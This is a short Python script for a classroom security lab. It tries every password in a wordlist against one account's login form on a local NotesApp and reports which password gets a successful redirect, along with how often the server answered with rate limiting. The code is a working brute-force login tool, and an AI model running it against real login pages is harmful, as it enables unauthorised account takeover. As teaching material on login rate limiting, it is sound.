"""guess.py - try every password of a list on ONE account.

Class 13 lab. Use it ONLY on your own NotesApp, on your own machine.

    python3 guess.py admin passwords.txt
"""
import http.client
import os
import sys
import time
import urllib.parse

HOST = "localhost"
PORT = int(os.environ.get("NOTESAPP_PORT", "8080"))


def try_login(username, password):
    """Send one login. Return the HTTP status code of the answer.

    302 = logged in (redirect to the home page)
    200 = wrong password (the login page again)
    429 = too many requests (the server refuses to check)
    """
    body = urllib.parse.urlencode({"username": username, "password": password})
    conn = http.client.HTTPConnection(HOST, PORT)
    conn.request("POST", "/login", body,
                 {"Content-Type": "application/x-www-form-urlencoded"})
    status = conn.getresponse().status
    conn.close()
    return status


if __name__ == "__main__":
    username, wordlist = sys.argv[1], sys.argv[2]
    passwords = open(wordlist).read().split()
    answers = {}                      # status code -> how many times we got it
    found = None
    start = time.time()
    for n, password in enumerate(passwords, 1):
        status = try_login(username, password)
        answers[status] = answers.get(status, 0) + 1
        print(f"try {n:3}  {password:15} -> {status}")
        if status == 302:
            found = password
            break
    seconds = time.time() - start

    print()
    print(f"{n} tries in {seconds:.1f} seconds. Answers: {answers}")
    if found:
        print(f"FOUND: {username} / {found}")
    else:
        print("Not found.")
